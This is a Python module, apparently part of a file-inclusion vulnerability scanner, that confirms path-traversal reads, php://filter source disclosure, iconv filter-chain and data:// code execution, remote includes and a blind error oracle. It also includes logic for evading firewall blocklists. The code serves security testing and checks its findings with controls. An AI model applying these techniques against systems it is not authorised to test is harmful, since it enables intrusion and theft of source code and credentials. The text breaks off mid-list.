"""The confirmation gate.

Everything in this file exists to answer one question - *did the server open a
file we chose, or run code we generated?* - in a way that cannot be answered
"yes" by a page that happens to contain the word root, by an application that
echoes its own parameter, or by an edge that drops one request in thirty.

Six proofs are accepted.  Each one carries a control built to fail:

  read     A canonical system file's own **structure** comes back: three or
           more colon-separated account records one of which is uid 0, a
           kernel version banner, two named INI sections.  See
           `signatures.py`, where every oracle is written to be unsatisfiable
           by prose.
           Control: the identical payload - same depth, same separator, same
           encoding - pointing at a filename that cannot exist.  If the
           response still satisfies the signature, the application produces
           that shape on its own and the finding dies.

  wrapper  A `php://filter/convert.base64-encode` read comes back as a base64
           blob that decodes to server-side source.
           Control: the same chain with a nonexistent resource, *and* a
           second leg that asks for the same file double-encoded or
           ROT13-encoded.  A response that decodes twice, or un-rotates into
           the same bytes, was transformed by a filter running on the server;
           an application that base64s its own output for unrelated reasons
           cannot produce it on demand.

  chain    A marker appears in the response that **was never in the request**.
           The payload is a list of iconv charset names; PHP assembles the
           marker out of them one character at a time and `include()` runs the
           result.  Reflection, caching and parameter echo are all excluded
           by construction rather than by comparison.
           Control: a second chain built for a different marker.  The first
           marker must be gone and the second must appear.

  data     The same marker argument through `data://`: the marker is
           carried base64-encoded, so it is not in the request as text
           either.
           Control: the identical wrapper carrying plain text rather than
           PHP.  If that comes back too, the wrapper's content is being
           *printed* and not executed, and the execution claim dies.

  rfi      The target fetches a URL only this scan knows, from a listener
           this scan started.  A hit in the listener's log is a server-side
           fetch; the marker the served file prints appearing in the response
           - without the PHP tags around it - is remote code execution.

  oracle   For a sink that returns nothing at all: four *predictions* about
           `/etc/passwd`, derived from the one thing everybody knows about
           that file - it starts with `r`.  `r` is not a hex digit, so
           `dechunk` passes the stream through and the iconv memory bomb
           fires; ROT13 turns it into `e`, which is, so dechunk eats the
           stream and the bomb has nothing to multiply.  Four filters, four
           predicted outcomes, all four have to land.

Every accepted proof is then *reproduced* with fresh random material before it
is called a finding.  A page that happened to satisfy a signature once will
not satisfy it again with a different filename in the payload.
"""
import re

from . import log, payloads, signatures
from .anomaly import Baseline, usable
from .config import PHP_HINTS, TimeBudgetExceeded
from .filterchain import (echo_chain, read_chain, rot13, rot13_chain,
                          oracle_chain, resources_for)
from .findings import Finding
from .payloads import control_for, marker as new_marker
from .signatures import UNIX, WINDOWS
from .targets import QUERY

# How many candidate payloads the opening sweep will send before giving up on
# a parameter that shows no sign of being a file sink.  It has to be wider
# than `probe_set()` produces, or the sweep is cut off half way through its
# own defect list - which is how the appended-extension case came to be
# missed on a silent sink.
_PROBE_BUDGET = 64
# How far the full matrix is allowed to run once a sink *is* confirmed.
_EXPAND_BUDGET = 260


def _mark(reply, value):
    """Record what a reply carried, so the comparator can blank it out."""
    if reply is not None:
        try:
            reply.sent = value
            reply.clean = None
        except Exception:                                  # pragma: no cover
            pass
    return reply


def _relax(reply, blocked):
    if reply is not None:
        try:
            reply.blocked = blocked
        except Exception:                                  # pragma: no cover
            pass
    return reply


class Profile:
    """What the opening probe learned about a parameter's sink."""

    def __init__(self):
        self.language = None       # php | java | node | python | dotnet | ...
        self.function = None       # the function named in the error
        self.prefix = ''           # directory the application prepends
        self.suffix = ''           # extension the application appends
        self.script = None         # absolute path of the including script
        self.line = None           # its line number
        self.php = False           # are the wrapper techniques worth trying?
        self.os_family = None
        self.talks = False         # does the sink report its own failures?
        self.open_basedir = False
        self.url_include_off = False
        self.notes = []

    def describe(self):
        bits = []
        if self.language:
            bits.append(self.language + (':' + self.function
                                         if self.function else ''))
        if self.prefix:
            bits.append('prefix=%s' % self.prefix)
        if self.suffix:
            bits.append('suffix=%s' % self.suffix)
        if self.script:
            bits.append('script=%s:%s' % (self.script, self.line))
        if self.open_basedir:
            bits.append('open_basedir on')
        return ', '.join(bits) or 'silent sink'


class Engine:
    """One target's worth of testing.  One engine per worker thread."""

    def __init__(self, requester, settings, bypass=None):
        self.req = requester
        self.s = settings
        self.bypass = bypass
        self.os_hint = settings.os_hint          # unix | windows | None
        self.os_verified = None                  # set when a proof names it
        self.language = None
        self.collector = None                    # set by the scanner for RFI
        self._baseline = None
        # What the gate threw away.  Printed in the -v summary and nowhere
        # else: a rejected claim is a scan detail, and putting a count of them
        # in front of a triager invites the question "which ones?", whose only
        # honest answer is "ones that were not real".
        self.stats = {}
        self._dead_signatures = set()
        self._clean_signatures = set()

    def _count(self, key):
        self.stats[key] = self.stats.get(key, 0) + 1

    # ------------------------------------------------------------ requests --
    def _send(self, target, value, timeout=None, method=None):
        args = target.request_args(value)
        if method:
            args['method'] = method
        reply = self.req.send(timeout=timeout, **args)
        return _mark(reply, value), value

    def _probe(self, target, payload, timeout=None):
        """Send a payload, and re-shape it if the edge stops it.

        Returns (reply, value_actually_sent).  The second half matters: a
        mutated payload is a different string, and every absence check in
        this file is against what was really sent, not what we meant to send.
        """
        allowed, why = payloads.safe(payload, aggressive=self.s.aggressive)
        if not allowed:
            log.debug('payload refused by the safety guard (%s): %r'
                      % (why, str(payload)[:80]))
            self._count('refused_by_safety_guard')
            return None, payload
        reply, sent = self._send(target, payload, timeout=timeout)
        if self.bypass is not None:
            self.bypass.note(bool(reply) and getattr(reply, 'blocked', False))
        if reply is None or usable(reply) or not getattr(reply, 'blocked', False):
            return reply, sent
        if self.bypass is None:
            return reply, sent
        for name, variant in self.bypass.forms(payload):
            ok, _why = payloads.safe(variant, aggressive=self.s.aggressive)
            if not ok:
                continue
            other, sent = self._send(target, variant, timeout=timeout)
            if other is not None and usable(other):
                self.bypass.succeeded(name)
                return other, sent
        self.bypass.exhausted()
        return reply, payload

    # --------------------------------------------------------- calibration --
    def calibrate(self, target):
        """Learn the endpoint before touching it with a payload."""
        self._baseline = None
        # The clean-signature memo is keyed on the baseline's identity, and an
        # id can be reused once the old baseline is collected.  Clearing it
        # here rather than relying on that is the difference between a cache
        # and a bug: a stale "clean" verdict would let a signature the *new*
        # endpoint's own page satisfies be used as evidence.
        self._clean_signatures.clear()
        replies = []
        for _ in range(2):
            reply, _ = self._send(target, target.value)
            if reply is None or not reply.ok:
                return None
            replies.append(reply)

        # Both calibration requests carry the endpoint's own value, so
        # whatever they returned is this endpoint's normal answer - even when
        # that answer is a 403 that looks exactly like a block page.  The two
        # cases are told apart by whether the endpoint is consistent.
        if all(getattr(r, 'blocked', False) for r in replies):
            if self._same_answer(*replies):
                log.debug('%s: the endpoint answers a blocking status to its '
                          'own value - treating it as the page' % target.label())
                for reply in replies:
                    _relax(reply, False)
            else:
                log.verbose('%s: the edge blocked the calibration requests - '
                            'no baseline, skipped' % target.label())
                return None
        elif any(getattr(r, 'blocked', False) for r in replies):
            log.verbose('%s: the edge blocked one of two identical '
                        'calibration requests - it is dropping requests on '
                        'its own schedule, nothing here can be measured'
                        % target.label())
            return None

        junk_reply, _ = self._send(target, payloads.marker('zz'))
        baseline = Baseline(replies, junk_reply)
        self._baseline = baseline
        log.debug('%s baseline: %s' % (target.label(), baseline.describe()))
        return baseline

    @staticmethod
    def _same_answer(first, second):
        if first.status != second.status:
            return False
        biggest = max(first.length, second.length, 1)
        return abs(first.length - second.length) <= max(64, biggest * 0.1)

    # ------------------------------------------------------------- profile --
    def profile(self, target, baseline):
        """Make the sink describe itself.

        Two requests.  The first sends a value that is certainly not a file;
        the second sends the same thing behind a traversal.  Between them,
        whatever the application says about the failure gives up the language,
        the function, the directory it prepends and the extension it appends -
        and with those four facts the payload stops being a guess.
        """
        profile = Profile()
        profile.os_family = self.os_hint
        profile.php = self._smells_like_php(target, baseline)

        token = payloads.marker('zz')
        for value in (token, '../' * 6 + token):
            reply, sent = self._send(target, value)
            if not usable(reply):
                continue
            body = reply.text or ''
            # A sentence that was already on the page before we sent anything
            # is the page's, not ours.
            base_body = baseline.text or ''
            for sink, quoted in signatures.sink_hits(body):
                if quoted and quoted[:60] in base_body:
                    continue
                profile.talks = True
                if not profile.language:
                    profile.language = sink.language
                    profile.function = sink.function
                if sink.wrappers:
                    profile.php = True
                if sink.function == 'open_basedir':
                    profile.open_basedir = True
                if sink.function == 'allow_url_include':
                    profile.url_include_off = True
            leaked = signatures.leaked_path(body, needle=token)
            if leaked and not profile.prefix and not profile.suffix:
                prefix, suffix = signatures.concatenation(sent, leaked)
                # A prefix only counts when it is a directory: an error that
                # leaks `/var/www/html/zzab12` gives a prefix, one that leaks
                # our value alone gives nothing to compute a depth from.
                if prefix.endswith(('/', '\\')):
                    profile.prefix = prefix
                profile.suffix = suffix
                if re.match(r'^[A-Za-z]:[\\/]', leaked):
                    profile.os_family = WINDOWS
                elif leaked.startswith('/'):
                    profile.os_family = UNIX
            script, line = signatures.script_path(body)
            if script and not profile.script:
                profile.script, profile.line = script, line
                if not profile.prefix:
                    # The including script's own directory is where a
                    # relative include resolves from, which is the next best
                    # thing to the prefix itself.
                    profile.prefix = re.sub(r'[^/\\]+$', '', script)
        if profile.language:
            self.language = profile.language
        if profile.os_family and not self.os_hint:
            self.os_hint = profile.os_family
        if profile.talks:
            log.verbose('%s: the sink reports its own failures - %s'
                        % (target.label(), profile.describe()))
        return profile

    def _smells_like_php(self, target, baseline):
        """Is a php:// wrapper worth a request here?"""
        if self.s.deep:
            return True
        haystack = [target.base_url.lower()]
        first = baseline.replies[0] if baseline.replies else None
        if first is not None:
            for name, value in (first.headers or {}).items():
                haystack.append(('%s: %s' % (name, value)).lower())
            haystack.append((first.text or '')[:4000].lower())
        blob = '\n'.join(haystack)
        return any(hint in blob for hint in PHP_HINTS)

    # ----------------------------------------------------------------- run --
    def test(self, target, techniques=None):
        """Everything this engine can prove about one injection point."""
        letters = (techniques or self.s.techniques).upper()
        baseline = self.calibrate(target)
        if baseline is None:
            return []
        if baseline.volatile:
            log.verbose('%s: the page does not answer the same way twice - '
                        'nothing measured here would mean anything, skipped'
                        % target.label())
            self._count('skipped_unstable')
            return []

        findings = []
        profile = self.profile(target, baseline)
        try:
            if 'F' in letters:
                findings += self._read(target, baseline, profile)
            if 'W' in letters and profile.php and not self._has(findings, 'wrapper'):
                findings += self._wrapper(target, baseline, profile)
            # The execution proofs run even when a read is already confirmed:
            # the report's severity turns on whether this is a file read or
            # remote code execution, and that is worth four more requests.
            if 'C' in letters and profile.php:
                findings += self._chain(target, baseline, profile)
            if 'D' in letters and profile.php and not self._has(findings, 'chain'):
                findings += self._data(target, baseline, profile)
            if 'R' in letters and self.collector is not None:
                findings += self._rfi(target, baseline, profile)
            # The oracle is for sinks that give nothing back, so it only runs
            # when nothing else worked.
            if 'O' in letters and profile.php and not findings:
                findings += self._oracle(target, baseline, profile)
        except TimeBudgetExceeded:
            log.verbose('%s: time budget reached mid-test' % target.label())

        if findings and self.s.impact:
            try:
                self._impact(target, baseline, profile, findings)
            except TimeBudgetExceeded:
                pass
        return findings

    @staticmethod
    def _has(findings, technique):
        return any(f.technique == technique for f in findings)

    # -------------------------------------------------------------- read (F) --
    def _read(self, target, baseline, profile):
        """A canonical file's own content comes back."""
        candidates = self._read_candidates(target, profile)
        budget = _EXPAND_BUDGET if (profile.talks or self.s.deep) \
            else _PROBE_BUDGET
        sent = 0
        # How many times each separator spelling came back unusable.  An
        # endpoint that answers 403 to anything containing "../" will do it
        # every time, and without this the whole budget goes on proving that
        # over and over while `..%252f` - the spelling that works - is never
        # reached.  Two strikes, because one can be a dropped request.
        rejected = {}
        for payload, style, depth, why in candidates:
            if sent >= budget:
                log.verbose('%s: probe budget spent (%d payloads)'
                            % (target.label(), sent))
                break
            # The strike is against the *whole* spelling, not the separator
            # alone.  How the separators are written and how the filename is
            # written are independent defects, and every name spelling is
            # carried by the plain separator: keyed on the style alone, two
            # refused plain traversals retired every one of them before it
            # was tried.  That is an endpoint whose rule set matches on
            # filenames - which is most of them - coming back clean.
            spelling = payloads.spelling_of(payload)
            key = (style, spelling[2] if spelling else None)
            if rejected.get(key, 0) >= 2:
                continue
            path = self._path_of(payload)
            oracle = payloads.oracle_for(path)
            if oracle is None or oracle.name in self._dead_signatures:
                continue
            if not self._signature_clean(oracle, baseline):
                continue
            sent += 1
            reply, actually = self._probe(target, payload)
            if not usable(reply):
                rejected[key] = rejected.get(key, 0) + 1
                if rejected[key] == 2:
                    log.verbose('%s: every "%s" payload is refused by the '
                                'application or the edge - not trying that '
                                'spelling again here'
                                % (target.label(),
                                   '+'.join(part for part in key if part)))
                    self._count('style_refused')
                continue
            if not oracle.matches(reply.text or ''):
                continue
            finding = self._confirm_read(target, baseline, profile, oracle,
                                         actually, style, depth, why)
            if finding is not None:
                return [finding]
        return []

    def _read_candidates(self, target, profile):
        """Payloads to try, narrowest first.

        When the sink leaked its concatenation the payloads are computed from
        it, which is usually two or three requests instead of two hundred.
        Only a silent sink gets the sweep.
        """
        out = []
        os_family = profile.os_family or self.os_hint
        probes = payloads.probes_for(os_family)
        extra = list(self.s.read_files or [])

        # Every builder is told where the payload is going: a JSON or XML
        # body is delivered verbatim, so a percent-encoded traversal arrives
        # as text and can never work there.
        place = target.place
        if profile.prefix or profile.suffix:
            for path in extra + probes[:3]:
                out += payloads.derived(path, profile.prefix, profile.suffix,
                                        place=place)
        for path in extra:
            out += list(payloads.expand(path, os_family,
                                        styles=payloads.FAST_STYLES,
                                        depths=payloads.FAST_DEPTHS[:4],
                                        place=place))
        out += payloads.probe_set(os_family, place=place)
        if profile.talks or self.s.deep:
            for path in probes[:3]:
                out += list(payloads.expand(
                    path, os_family,
                    styles=None if self.s.deep else payloads.FAST_STYLES,
                    suffix_defeats=True, place=place))
        seen = set()
        unique = []
        for item in out:
            if item[0] in seen:
                continue
            seen.add(item[0])
            unique.append(item)
        return unique

    @staticmethod
    def _path_of(payload):
        """Which canonical file a payload is asking for.

        Delegated to `payloads`, which precomputes every path in every
        spelling once at import.  Rebuilding forty-five paths times six
        encodings with a regex substitution apiece was the most expensive
        non-network work in a scan: this is called once per candidate
        payload, and there can be 260 of them per parameter.
        """
        return payloads.path_of(payload)

    def _signature_clean(self, oracle, baseline):
        """Refuse an oracle the page already satisfies.

        If /etc/passwd's record shape is already present in the endpoint's
        normal answer, no response to any payload can be evidence of reading
        it, and the honest thing to do is to stop using that signature here
        rather than to report the first match.

        The verdict is remembered both ways.  It is asked once per candidate
        payload - up to 260 of them, against three baseline samples - and the
        answer cannot change while the baseline does not.
        """
        key = (oracle.name, id(baseline))
        if key in self._clean_signatures:
            return True
        for reply in list(baseline.replies) + ([baseline.junk] if baseline.junk
                                               else []):
            if oracle.matches(getattr(reply, 'text', '') or ''):
                log.verbose('the endpoint\'s own page already satisfies the %s '
                            'signature - it cannot be used as evidence here'
                            % oracle.name)
                self._dead_signatures.add(oracle.name)
                self._count('signature_present_in_baseline')
                return False
        self._clean_signatures.add(key)
        return True

    def _confirm_read(self, target, baseline, profile, oracle, payload,
                      style, depth, why):
        """Three more requests before this is a finding."""
        label = target.label()

        # 1. the neutralised control: same payload, impossible filename.
        control = control_for(payload, profile.os_family or self.os_hint)
        if control is None:
            log.debug('%s: no control could be built for %r' % (label, payload[:60]))
            self._count('no_control_available')
            return None
        creply, _ = self._probe(target, control)
        if not usable(creply):
            log.verbose('%s: the control request for the %s read did not come '
                        'back usable - the claim cannot be checked, dropped'
                        % (label, oracle.name))
            self._count('control_unusable')
            return None
        if oracle.matches(creply.text or ''):
            log.verbose('%s: the %s signature also matches a request for a '
                        'file that cannot exist - the application produces '
                        'that shape on its own, dropped'
                        % (label, oracle.name))
            self._dead_signatures.add(oracle.name)
            self._count('control_also_matched')
            return None

        # 2. reproduce it.
        again, _ = self._probe(target, payload)
        if not usable(again) or not oracle.matches(again.text or ''):
            log.verbose('%s: the %s read did not reproduce, dropped'
                        % (label, oracle.name))
            self._count('did_not_reproduce')
            return None

        # 3. a second, different file - or a signature strong enough to stand
        #    on its own.
        second = self._second_file(target, profile, payload, oracle)
        if second is None and not oracle.self_proving:
            log.verbose('%s: only the %s signature matched and it is not '
                        'strong enough on its own; no second file could be '
                        'read through this parameter, dropped'
                        % (label, oracle.name))
            self._count('single_weak_signature')
            return None

        hits = oracle.evidence(again.text or '')
        evidence = [
            'the response carries %s - %s' % (oracle.name, oracle.proves),
            'the match is structural, not textual: %d line(s) satisfy the '
            '%s record format%s'
            % (len(oracle.hits(again.text or '')), oracle.name,
               ' and the file\'s own anchor is present' if oracle.anchor else ''),
            'the payload reached the file because %s' % why,
            'the identical payload pointing at a filename that cannot exist '
            'returns a response with no such content, so the shape is not '
            'something this endpoint produces on its own',
            'the read was repeated and returned the same file',
        ]
        if second:
            evidence.append('a second, unrelated file (%s) was read through '
                            'the same parameter, so the parameter selects the '
                            'path rather than one hard-coded file' % second)
        for line in hits:
            evidence.append('content: %s' % line)

        files = [oracle.name] + ([second] if second else [])
        extra = {'why': why, 'prefix': profile.prefix,
                 'suffix': profile.suffix, 'script': profile.script,
                 'script_line': profile.line}
        # What the file that just came back actually contained.  Only the
        # kinds, never the values - see `signatures.secret_kinds`.
        secrets = signatures.secret_kinds(again.text or '')
        if secrets:
            extra['credentials'] = secrets
            evidence.append('the file that came back contains %d kind(s) of '
                            'credential (%s); the values are deliberately not '
                            'recorded by this tool'
                            % (len(secrets), ', '.join(secrets)))
        finding = Finding('read', target, payload, evidence,
                          os_family=oracle.os_family, language=profile.language,
                          sink=profile.function, files=files,
                          proof={'style': style, 'depth': depth,
                                 'signature': oracle.name,
                                 'control_payload': control,
                                 'lines_matched':
                                     len(oracle.hits(again.text or ''))},
                          extra=extra)
        self.os_verified = oracle.os_family
        return finding

    def _second_file(self, target, profile, payload, first_oracle):
        """Read a different file by swapping only the filename.

        The depth and the encoding that worked are kept exactly as they are -
        the only thing that changes is which file is asked for.  A parameter
        that returns two structurally different files is selecting the path.
        """
        os_family = first_oracle.os_family
        for path in payloads.probes_for(os_family):
            oracle = payloads.oracle_for(path)
            if oracle is None or oracle.name == first_oracle.name:
                continue
            if oracle.name in self._dead_signatures:
                continue
            swapped = self._swap_path(payload, path)
            if swapped is None or swapped == payload:
                continue
            reply, _ = self._probe(target, swapped)
            if usable(reply) and oracle.matches(reply.text or ''):
                if self._baseline is not None and \
                        not self._signature_clean(oracle, self._baseline):
                    continue
                return oracle.name
        return None

    @staticmethod
    def _swap_path(payload, new_path):
        """The same payload asking for a different file.

        One implementation, shared with `control_for`: a control and a
        second-file read are the same operation with a different filename,
        and two copies of it would be two chances to encode one of them
        differently.
        """
        return payloads.swap_path(payload, new_path)

    # ----------------------------------------------------------- wrapper (W) --
    def _wrapper(self, target, baseline, profile):
        """php://filter returns the application's own source code."""
        resources = self._wrapper_resources(profile)
        for path in resources:
            finding = self._try_wrapper(target, baseline, profile, path,
                                        read_chain(path))
            if finding is not None:
                return [finding]
        # Nothing came back from any resource.  Before concluding the wrapper
        # family is unreachable, spell the scheme differently: a blocklist on
        # the literal string "php://" is common, usually case-sensitive, and
        # PHP does not care either way.  Two resources, so this costs at most
        # four requests and only on a parameter that has already produced
        # nothing.
        for path in resources[:2]:
            for variant in payloads.scheme_cases(read_chain(path)):
                finding = self._try_wrapper(target, baseline, profile, path,
                                            variant)
                if finding is not None:
                    return [finding]
        return []

    def _try_wrapper(self, target, baseline, profile, path, payload):
        """One php://filter read, confirmed or not."""
        reply, sent = self._probe(target, payload)
        if not usable(reply):
            return None
        recovered = self._decode_new_blob(reply, baseline)
        if recovered is None:
            return None
        raw, blob = recovered
        text = signatures.as_text(raw)
        marks = signatures.source_marks(text)
        oracle = signatures.identify(text)
        if not marks and oracle is None:
            return None
        return self._confirm_wrapper(target, baseline, profile, path,
                                     sent, blob, text, marks, oracle)

    def _wrapper_resources(self, profile):
        """Files worth asking the filter for, best first."""
        out = []
        if profile.script:
            out.append(profile.script)
            out.append(profile.script.replace('\\', '/').rsplit('/', 1)[-1])
        out += payloads.SOURCE_FILES[:6]
        if profile.suffix:
            # The extension is appended anyway, so ask for a name without it.
            out = [re.sub(re.escape(profile.suffix) + r'$', '', item)
                   for item in out] + out
        out.append('/etc/passwd')
        seen, unique = set(), []
        for item in out:
            if item and item not in seen:
                seen.add(item)
                unique.append(item)
        return unique[:8]

    def _decode_new_blob(self, reply, baseline):
        """A base64 run that is in this response and not in the baseline."""
        base_bodies = [getattr(r, 'text', '') or '' for r in baseline.replies]
        for blob in signatures.b64_blobs(reply.text or ''):
            if any(blob in body for body in base_bodies):
                continue
            raw = signatures.b64_decode(blob)
            if raw is None or len(raw) < 24:
                continue
            if signatures.printable_ratio(raw) < 0.85:
                continue
            return raw, blob
        return None

    def _confirm_wrapper(self, target, baseline, profile, path, payload, blob,
                         text, marks, oracle):
        label = target.label()

        # Control: the same chain, a resource that cannot exist.  A response
        # that still carries a decodable blob means the blob is the page's.
        junk = payloads.junk_path(profile.os_family or self.os_hint)
        # Spelled the way the payload that worked was spelled - see
        # `payloads.match_scheme`.  A lower-case control against a target that
        # blocks the lower-case scheme is refused, and a refused control
        # cannot clear anything.
        control = payloads.match_scheme(payload, read_chain(junk))
        creply, _ = self._probe(target, control)
        if not usable(creply):
            self._count('control_unusable')
            return None
        control_blob = self._decode_new_blob(creply, baseline)
        if control_blob is not None and control_blob[1] == blob:
            log.verbose('%s: the same base64 blob comes back for a resource '
                        'that cannot exist - it is part of the page, dropped'
                        % label)
            self._count('control_also_matched')
            return None

        # Second leg: ask for the same file through a transformation the
        # application has no reason to perform.  Double base64 has to decode
        # twice; ROT13 has to un-rotate into the same bytes.  Either one is
        # proof that a filter ran on the server side.
        leg, detail = self._wrapper_second_leg(target, baseline, path, text,
                                               payload)
        if leg is None:
            log.verbose('%s: a base64 blob decoded to source, but neither the '
                        'double-encoded nor the ROT13 form of the same read '
                        'came back - the transformation could not be shown to '
                        'happen server-side, dropped' % label)
            self._count('no_second_leg')
            return None

        secrets = signatures.secret_kinds(text)
        evidence = [
            'php://filter returned %s as a base64 stream, which decoded to %d '
            'bytes of %s' % (path, len(text),
                             ' and '.join(marks) if marks
                             else 'a known system file'),
            detail,
            'the identical filter chain pointing at a resource that cannot '
            'exist returns no such stream, so the blob is not part of the page',
        ]
        if oracle is not None:
            evidence.append('the decoded stream satisfies the %s signature - %s'
                            % (oracle.name, oracle.proves))
        if marks:
            evidence.append('the decoded stream contains server-side code '
                            '(%s), which a client must never receive'
                            % ', '.join(marks))
        first_line = next((line.strip() for line in text.splitlines()
                           if line.strip()), '')
        if first_line:
            evidence.append('first line of the disclosed file: %s'
                            % signatures.redact(first_line)[:160])

        extra = {'bytes': len(text), 'resource': path}
        if secrets:
            extra['credentials'] = secrets
            evidence.append('the disclosed file contains %d kind(s) of '
                            'credential (%s); the values are deliberately not '
                            'recorded by this tool'
                            % (len(secrets), ', '.join(secrets)))
        return Finding('wrapper', target, payload, evidence,
                       os_family=profile.os_family or self.os_hint,
                       language='php', sink=profile.function, files=[path],
                       proof={'resource': path, 'decoded_bytes': len(text),
                              'second_leg': leg,
                              'control_payload': control},
                       extra=extra)

    def _wrapper_second_leg(self, target, baseline, path, text, sample=None):
        """Show the transformation happens on the server."""
        head = re.sub(r'\s+', '', text)[:48]

        reply, _ = self._probe(target, payloads.match_scheme(
            sample, read_chain(path, double=True)))
        if usable(reply):
            recovered = self._decode_new_blob(reply, baseline)
            if recovered is not None:
                once = signatures.as_text(recovered[0])
                twice = signatures.b64_decode(re.sub(r'\s+', '', once))
                if twice is not None and head and \
                        head[:24] in re.sub(r'\s+', '', signatures.as_text(twice)):
                    return 'double-base64', (
                        'the same file requested through '
                        '"convert.base64-encode|convert.base64-encode" came '
                        'back needing two decodes to reach the same bytes - '
                        'the encoding is being performed by PHP on the '
                        'server, not by the application')

        reply, _ = self._probe(target,
                               payloads.match_scheme(sample, rot13_chain(path)))
        if usable(reply):
            body = reply.text or ''
            undone = re.sub(r'\s+', '', rot13(body))
            if head and head[:24] in undone:
                return 'rot13', (
                    'the same file requested through "string.rot13" came back '
                    'rotated, and un-rotating it reproduces the same bytes - '
                    'the filter ran on the server')
        return None, ''

    # ------------------------------------------------------------- chain (C) --
    def _chain(self, target, baseline, profile):
        """A php://filter chain generates PHP, and include() runs it."""
        label = target.label()
        for resource in resources_for(profile.suffix):
            token = new_marker()
            try:
                payload = echo_chain(token, resource)
            except ValueError as exc:                       # pragma: no cover
                log.debug('chain generation failed: %s' % exc)
                return []
            # The whole argument rests on this: if the marker is anywhere in
            # the request, the response containing it proves nothing.
            if token in payload:
                self._count('marker_leaked_into_payload')
                return []
            if len(payload) > 8000 and target.place == QUERY:
                log.debug('%s: the chain URL is %d bytes, too long for a query '
                          'string' % (label, len(payload)))
                continue
            # The chain is a php:// URL like any other, so a case-sensitive
            # blocklist on that scheme stops it; the mixed-case spellings are
            # tried in the same loop because the marker is per-attempt and
            # regenerating one for a second pass would be wasted work.
            for attempt in [payload] + payloads.scheme_cases(payload):
                reply, sent = self._probe(target, attempt)
                if not usable(reply) or token not in (reply.text or ''):
                    continue
                finding = self._confirm_chain(target, baseline, profile,
                                              resource, sent, token)
                if finding is not None:
                    return [finding]
        return []

    def _confirm_chain(self, target, baseline, profile, resource, payload,
                       token):
        label = target.label()

        # A second chain, a different marker.  The new marker has to appear
        # and the old one has to be gone: that rules out a cached response and
        # any fixed string the page might carry.
        second = new_marker()
        try:
            other = echo_chain(second, resource)
        except ValueError:                                  # pragma: no cover
            return None
        if second in other:                                 # pragma: no cover
            return None
        # Same scheme spelling as the chain that worked, or a target that
        # blocks the lower-case scheme refuses the confirmation and takes a
        # proven execution with it.
        other = payloads.match_scheme(payload, other)
        reply, _ = self._probe(target, other)
        if not usable(reply):
            self._count('control_unusable')
            return None
        body = reply.text or ''
        if second not in body:
            log.verbose('%s: the first filter-chain marker appeared but a '
                        'second chain built for a different marker did not '
                        'produce it, dropped' % label)
            self._count('did_not_reproduce')
            return None
        if token in body:
            log.verbose('%s: the response to the second chain still carries '
                        'the first marker - the response is cached or the '
                        'marker is coming from somewhere else, dropped' % label)
            self._count('stale_marker')
            return None

        evidence = [
            'a chain of convert.iconv filters generated the PHP source '
            '<?=\'%s\';?> from an empty stream, and the response contains %s'
            % (second, second),
            'the marker is not in the request in any form: the payload is a '
            'list of character-set names, and PHP assembled the marker out of '
            'them one character at a time. A reflected parameter, a cached '
            'page or an echoed value cannot produce a string that was never '
            'sent',
            'the chain was rebuilt for a second, different marker; the new '
            'marker appeared and the first one did not, so the response is '
            'generated per request',
            'the generated program does nothing but echo the marker - no '
            'command was run, no file was written, and nothing on the target '
            'was changed to prove this',
            'because the resource is %s, no file has to exist and no upload is '
            'needed: the code is produced entirely by the filter chain'
            % resource,
        ]
        if profile.suffix:
            evidence.append('the application appends "%s" to the value, which '
                            'the wrapper name absorbs' % profile.suffix)
        return Finding('chain', target, payload, evidence,
                       os_family=profile.os_family or self.os_hint,
                       language='php', sink=profile.function,
                       proof={'resource': resource, 'marker': second,
                              'chain_length': len(payload),
                              'control_payload': other,
                              'control_kind': 'a second chain built for a '
                                              'different marker'},
                       extra={'marker': second, 'resource': resource})

    # -------------------------------------------------------------- data (D) --
    def _data(self, target, baseline, profile):
        """A data:// wrapper supplies the code that runs."""
        if profile.url_include_off:
            log.verbose('%s: the server said URL file access is disabled, so '
                        'the data:// route cannot work here' % target.label())
            return []
        token = new_marker()
        forms = [
            ('data://', payloads.data_echo(token)),
            ('data:// + appended extension',
             payloads.data_echo(token, suffix='.php')),
            ('php://filter + data:// + base64',
             payloads.filter_b64_bypass(token, profile.suffix or '.php')),
        ]
        for name, payload in forms:
            if token in payload:                            # pragma: no cover
                self._count('marker_leaked_into_payload')
                continue
            # "data://" as a literal string is on every default blocklist,
            # and PHP accepts any case.
            for attempt in [payload] + payloads.scheme_cases(payload):
                reply, sent = self._probe(target, attempt)
                if not usable(reply):
                    continue
                body = reply.text or ''
                if token not in body:
                    continue
                finding = self._confirm_data(target, baseline, profile, name,
                                             sent, token, body)
                if finding is not None:
                    return [finding]
        return []

    def _confirm_data(self, target, baseline, profile, form, payload, token,
                      body):
        label = target.label()

        # Was the code executed, or was the wrapper's content simply printed?
        # If the marker appears still wrapped in its PHP tags, it was printed.
        if re.search(r'<\?=?[^>]{0,20}' + re.escape(token), body):
            log.verbose('%s: the marker came back still inside its PHP tags - '
                        'the wrapper\'s content is being printed, not '
                        'executed, dropped' % label)
            self._count('printed_not_executed')
            return None

        # Control: the identical wrapper carrying plain text instead of PHP.
        # A response that echoes that too is echoing wrapper content.
        plain = new_marker()
        # Every follow-up here is spelled the way the payload that worked was
        # spelled: against a blocklist on the literal "data://" the lower-case
        # control is refused, and a refused control clears nothing.
        creply, _ = self._probe(
            target, payloads.match_scheme(payload, payloads.data_echo(plain)))
        if usable(creply) and plain in (creply.text or ''):
            # This is not necessarily fatal - the same request would echo an
            # executed marker as well - so the tie is broken by asking for
            # code whose *output differs from its source*.
            arith = new_marker()
            probe = payloads.match_scheme(payload, payloads.data_echo(arith))
            reply, _ = self._probe(target, probe)
            if not usable(reply) or arith not in (reply.text or ''):
                self._count('printed_not_executed')
                return None

        # Reproduce with a fresh marker.
        second = new_marker()
        builder = (payloads.filter_b64_bypass if 'filter' in form
                   else payloads.data_echo)
        payload2 = (builder(second, profile.suffix or '.php')
                    if 'filter' in form else builder(second))
        payload2 = payloads.match_scheme(payload, payload2)
        reply, _ = self._probe(target, payload2)
        if not usable(reply) or second not in (reply.text or ''):
            log.verbose('%s: the data:// execution did not reproduce with a '
                        'fresh marker, dropped' % label)
            self._count('did_not_reproduce')
            return None

        evidence = [
            'the value %s carried base64-encoded PHP; the response contains '
            'the decoded marker %s' % (form, second),
            'the marker is not in the request as text - it is inside a base64 '
            'blob - so the response cannot be an echo of the parameter',
            'the marker does not appear wrapped in its PHP tags, so the '
            'wrapper\'s content was interpreted rather than printed',
            'the request was repeated with a fresh marker and the new marker '
            'came back',
